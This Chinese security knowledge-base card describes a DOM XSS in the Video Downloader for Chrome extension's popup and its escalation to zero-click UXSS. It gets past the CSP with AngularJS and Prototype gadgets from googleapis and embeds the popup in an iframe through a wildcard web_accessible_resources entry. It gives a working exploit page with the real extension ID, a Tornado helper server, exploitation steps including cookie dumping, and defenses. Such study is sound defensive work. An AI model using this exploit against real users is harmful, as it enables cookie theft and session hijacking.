---
id: web-generic-xss-chrome-extension-popup-dom-injection-csp-bypass-uxss
title: Chrome 扩展 popup 未转义拼接网页可控链接数据致 DOM XSS：CSP 白名单 googleapis 引 AngularJS/Prototype 绕过 + web_accessible_resources 通配 iframe popup 免交互升级 UXSS
type: scenario
domain: web
path: web/generic/xss
technique: chrome-extension-popup-dom-injection-csp-allowlist-web-accessible-resources-uxss
tags:
- xss
- universal-xss
- chrome-extension
- csp-bypass
- dom-xss
- web-accessible-resources
- angularjs
- iframe
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
affected_versions: Video Downloader for Chrome 5.0.0.12；Video Downloader Plus（原文未标版本）
verification:
  verified_by: V1348
  verified_at: '2026-12-17T06:14:33+08:00'
  notes: 已对照原文全文核对（原文无本地图片）：createDownloadSection 字符串拼接代码、getVideoLinks/addVideoLinks/getFileName 正则 [A-Za-z0-9()_ -]、size>1024 由 Tornado 通配路由 2048 字节响应满足、isVideoUrl 子串检查加 .flv、popup.js 的 get-video-links 与 append、CSP script-src 白名单 ajax.googleapis.com（无 unsafe-eval）、payload 与 Tornado 脚本、web_accessible_resources ["*"] 与扩展 ID、manifest 权限列表均与原文一致；最终 exploit 页面中实体被还原的说明与原文一致；affected_versions 按原文明确写出的扩展版本保留（Video Downloader for Chrome 5.0.0.12；Video Downloader Plus 原文未标版本）；原文未提 CVE。
url: /docs/web/generic/xss/web-generic-xss-chrome-extension-popup-dom-injection-csp-bypass-uxss/
draft: false
kb_aliases:
- Chrome 扩展 UXSS
- Video Downloader for Chrome XSS
- 扩展 popup DOM XSS 升级 UXSS
- web_accessible_resources 通配劫持
- chrome-extension:// iframe popup
- 扩展内容脚本采集数据注入 popup
---

## 一句话结论

Chrome 视频下载类扩展（Video Downloader for Chrome 5.0.0.12 等）的内容脚本把访问页面上攻击者可控的 `<a href>`/`<video src>`、标题等采集为 videoLinks 传给后台，popup 用字符串拼接生成 HTML 再经 jQuery `.append()` 渲染，`url` 未经任何转义即可闭合 `href="..."` 注入标签；利用其 CSP `script-src` 白名单里的 `ajax.googleapis.com` 加载 AngularJS 1.0.1 + Prototype 1.7.2.0（`ng-app ng-csp` + `{{$on.curry.call().alert(...)}}` 表达式逃逸）绕过无 unsafe-eval 的 CSP；再借 `web_accessible_resources: ["*"]` 让攻击者页面直接 iframe `chrome-extension://<id>/html/popup.html` 触发渲染，无需受害者点扩展图标，即在扩展上下文执行任意 JS——凭扩展的 cookies/tabs/webRequest 等权限转储浏览器 Cookie、拦截所有请求。

## 原理

- **输入来源是攻击者页面**：内容脚本 `vd.init()` 在页面加载时调 `vd.findVideoLinks(document.body)`，`vd.getVideoLinks` 遍历 `$(node).find('a')` 取 `attr('href')`、遍历 `<video>`/`<source>` 取 `src`，并 `getLinkTitleFromNode` 取标题（title/alt/属性/内部文本），push 进 videoLinks 经 `chrome.runtime.sendMessage` 发给后台。
- **后台只清洗了 fileName，没洗 url**：`vd.addVideoLinks` 对每条 `videoLink.fileName = vd.getFileName(videoLink.fileName)`，而 `getFileName` 只保留匹配 `/[A-Za-z0-9()_ -]/` 的字符（会把 `"`、`<`、`>` 等全部剥掉）；`videoLink.url` 原样保留。
- **三道准入门槛及绕过**：
  1. `!vd.isVideoLinkAlreadyAdded(...)`：正常去重；
  2. `videoLink.size > 1024`：`size` 来自 `vd.getVideoDataFromServer(url, ...)` 对该 url 发 XHR 后读响应头 `Content-Length`（readyState===2 时取 `Content-Type`/`Content-Length` 后 abort）——攻击者自建 Tornado 服务器用通配路由 `(r"/.*", WildcardHandler)` 对任意路径返回 `Content-Type: video/x-flv` 和 2048 字节 `"A"*2048`，稳定满足 >1024；
  3. `vd.isVideoUrl(videoLink.url)`：`url.indexOf(format) != -1` 判断是否含 mp4/flv/mov/webm 子串——在 payload 的 URL 末尾追加 `.flv`（或让路径含这些子串）即可通过。
- **sink 是 popup 的 HTML 字符串拼接**：popup.js 在 `$(document).ready` 查当前活动标签，发 `get-video-links` 消息取该 tab 的 videoLinks（若 `tabsData.url.indexOf('youtube.com') != -1` 则直接 return），逐条 `videoList.append(vd.createDownloadSection(videoLink))`；`createDownloadSection` 把 `videoData.url` 直接拼进 `<a ... href="' + videoData.url + '" ...>` 等属性，jQuery append 解析为 HTML 并执行注入的 `<script>`——`url` 中的 `"` 闭合属性、`>` 闭合标签，注入任意 HTML/脚本。
- **CSP 及绕过**：扩展 CSP 为 `script-src 'self' https://www.google-analytics.com https://ssl.google-analytics.com https://apis.google.com https://ajax.googleapis.com; style-src 'self' 'unsafe-inline' 'unsafe-eval'; connect-src *; object-src 'self'`——无 unsafe-inline、无 unsafe-eval，但白名单放行 `ajax.googleapis.com`，该域托管着旧版 AngularJS 1.0.1 与 Prototype 1.7.2.0。注入 `ng-app ng-csp` 元素 + 两个白名单 `<script src>` 后：`ng-csp` 让 AngularJS 进入 CSP 兼容模式（不用 eval/new Function 编译表达式），再由 AngularJS 1.0.1 表达式沙箱经 Prototype.js 的 Function.prototype.curry 逃逸（`{{$on.curry.call().alert(...)}}`）执行任意 JS；结尾 `<!--` 注释掉后续尾巴。
- **零交互放大（web_accessible_resources 通配）**：manifest 里 `"web_accessible_resources": ["*"]` 意味着任意网页都能 iframe 扩展内资源；攻击者页面先放好带 payload 的链接（内容脚本采集），1 秒后用 JS 把隐藏 iframe 的 src 设为 `chrome-extension://dcfofgiombegngbaofkeebiipcdgpnga/html/popup.html`，popup 自己查活动 tab 的 videoLinks 并渲染 → 自动触发 XSS，无需受害者点击扩展图标。
- **影响**：脚本在 `chrome-extension://` 源执行，可访问扩展 API 与 manifest 权限：`alarms, contextMenus, privacy, storage, cookies, tabs, unlimitedStorage, webNavigation, webRequest, webRequestBlocking, http://*/*, https://*/*, notifications`——可转储浏览器 cookie、拦截所有浏览器请求，以已登录用户身份与所有站点交互。

## 触发条件

- 受害者安装受影响扩展（原文：Video Downloader for Chrome 5.0.0.12，约 820 万用户；Video Downloader Plus，约 730 万用户），且版本含此 `createDownloadSection` 拼接实现与 `web_accessible_resources: ["*"]`。
- 受害者用带扩展的浏览器访问攻击者可控页面（http/https；URL 不含 youtube.com，否则 popup 提前 return）。
- 扩展 manifest CSP 把 `ajax.googleapis.com`（或含旧版 AngularJS/Prototype 的白名单域）放行在 `script-src`，且允许对象/脚本标签注入（无 nonce/hash/strict-dynamic）。
- 攻击者能用通配路由服务器满足 `Content-Length` > 1024 与 URL 含视频扩展名子串两项检查。

## 利用步骤

1. 搭建攻击服务器：Tornado 通配路由，任意路径返回 `Content-Type: video/x-flv` 及 2048 字节数据（`Content-Length: 2048`）。
2. 攻击页面放一个 `<a href>`，其 href 值为注入 payload（含 `"ng-app ng-csp><script src=https://ajax.googleapis.com/ajax/libs/angularjs/1.0.1/angular.js></script><script src=https://ajax.googleapis.com/ajax/libs/prototype/1.7.2.0/prototype.js></script>{{$on.curry.call().alert(...)}}<!--` 并以 `.flv` 收尾；原文最终页面中被翻译/渲染还原成裸标签，实际投递时引号需在 href 属性值内合法编码，使内容脚本读到的 href 为带引号的 payload 串）。
3. 页面加载后，扩展内容脚本自动采集该 `<a href>` 为 videoLinks 并通过 `add-video-links` 消息发给后台；后台对 url 发 XHR（拿到 Content-Length: 2048）、fileName 敏感字符被 `getFileName` 剥除（不影响 url 载体）、url 含 `.flv` → 通过三道检查写入 `vd.tabsData[tabId].videoLinks`。
4. 页面放 `<iframe src="about:blank" id="poc">`，`setTimeout(..., 1000)` 后设 `poc.src = "chrome-extension://<扩展ID>/html/popup.html"`（`web_accessible_resources: ["*"]` 允许嵌入）。
5. popup 加载后查活动 tab → `get-video-links` → `videoList.append(createDownloadSection(videoLink))` → HTML 注入，AngularJS 表达式求值执行任意 JS（在扩展源）。
6. 用扩展权限窃取数据：`chrome.cookies.getAll` 转储 Cookie、`chrome.webRequest` 监听/拦截全部请求，或读取所有 http/https 页面内容。

## PoC

原文最终 exploit 页面（经翻译/渲染后 HTML 实体被还原，原文 code）：

```html
<!DOCTYPE html>
<html>
<body>
    <a href="https://"ng-app ng-csp><script src=https://ajax.googleapis.com/ajax/libs/angularjs/1.0.1/angular.js></script><script src=https://ajax.googleapis.com/ajax/libs/prototype/1.7.2.0/prototype.js></script>{{$on.curry.call().alert('XSS in Video Downloader for Chrome by mandatory')}}<!--.flv">test</a>
    <iframe src="about:blank" id="poc"></iframe>
    <script>
    setTimeout(function() {
        document.getElementById("poc").setAttribute("src", "chrome-extension://dcfofgiombegngbaofkeebiipcdgpnga/html/popup.html");
    }, 1000);
    </script>
</body>
</html>
```

原文 Tornado 服务器（通配路由供 `Content-Length` > 1024 与视频类型）：

```python
import tornado.ioloop, tornado.web

class MainHandler(tornado.web.RequestHandler):
    def get(self):
        self.write(open("exploit.html").read())   # 上述攻击页面（原文为内嵌 HTML 字符串）

class WildcardHandler(tornado.web.RequestHandler):
    def get(self):
        self.set_header("Content-Type", "video/x-flv")
        self.write(("A" * 2048))

def make_app():
    return tornado.web.Application([(r"/", MainHandler), (r"/.*", WildcardHandler)])

if __name__ == "__main__":
    app = make_app(); app.listen(8888); tornado.ioloop.IOLoop.current().start()
```

popup 侧脆弱点（原文 `popup.js`/`vd.createDownloadSection`）：

```js
vd.createDownloadSection = function(videoData) {
    return '<li class="video"> \
        <a class="play-button" href="' + videoData.url + '" target="_blank"></a> \
        <div class="title" title="' + videoData.fileName + '">' + videoData.fileName + '</div> \
        <a class="download-button" href="' + videoData.url + '" data-file-name="' + videoData.fileName + videoData.extension + '">Download - ' + Math.floor(videoData.size * 100 / 1024 / 1024) / 100 + ' MB</a>\
        <div class="sep"></div></li>';
};
// videoList.append(vd.createDownloadSection(videoLink));  // url 未转义 → 闭合 href 注入
```

## 变体与关联

- 载荷变体：`{{$on.curry.call().alert(...)}}` 只是验证，可换成外带/窃取代码；同源 `apis.google.com` 等白名单域上的 JSONP/旧库也是替代 gadget。
- 关联：[[web-generic-xss-chrome-extension-getbundleurl-resource-path-concat-universal-xss]]（同为 Chrome 扩展 Universal XSS，但那条是 postMessage + `_getBundleUrl` 路径拼接注入脚本到所有 frame；本卡是内容脚本采集数据→popup DOM XSS→CSP 绕过→iframe popup 零交互）。
- 关联：[[web-generic-xss-csp-allowlist-cdn-angularjs-template-injection]]（同为白名单 CDN + AngularJS 模板注入，但需 unsafe-eval 且用 constructor.constructor；本卡用 ng-csp 无需 unsafe-eval，见 [[web-generic-xss-csp-allowlist-googleapis-angularjs-ng-csp-prototype-curry]]）。
- 关联：[[web-generic-xss-angularjs-sandbox-escape]]（`{{ }}` 沙箱逃逸本身）。

## 检测与防御

- 扩展侧：popup/任何视图对来自页面的数据一律文本绑定（textContent/jQuery .text()），构造 DOM 用 createElement + setAttribute，禁止字符串拼 HTML 后 append；对 url 做协议/来源白名单校验；manifest `web_accessible_resources` 不要用 `"*"`，只暴露必要文件并限定 `matches`；CSP 收紧 `script-src`（nonce/hash，禁第三方 CDN）；`fileName` 类白名单过滤不能替代对 url 的输出编码。
- 用户侧：升级/移除受影响扩展；对来源不明的高权限扩展（cookies/webRequestBlocking/全站 host 权限）保持警惕。
- 检测：审计扩展源码中 `createDownloadSection` 之类的拼接 + `.append(`；monitor `chrome-extension://<id>/html/popup.html` 被第三方页面 iframe 的情况；排查来自未知域、含 `"ng-app`、`<script src=https://ajax.googleapis.com`、`$on.curry` 的页面数据。
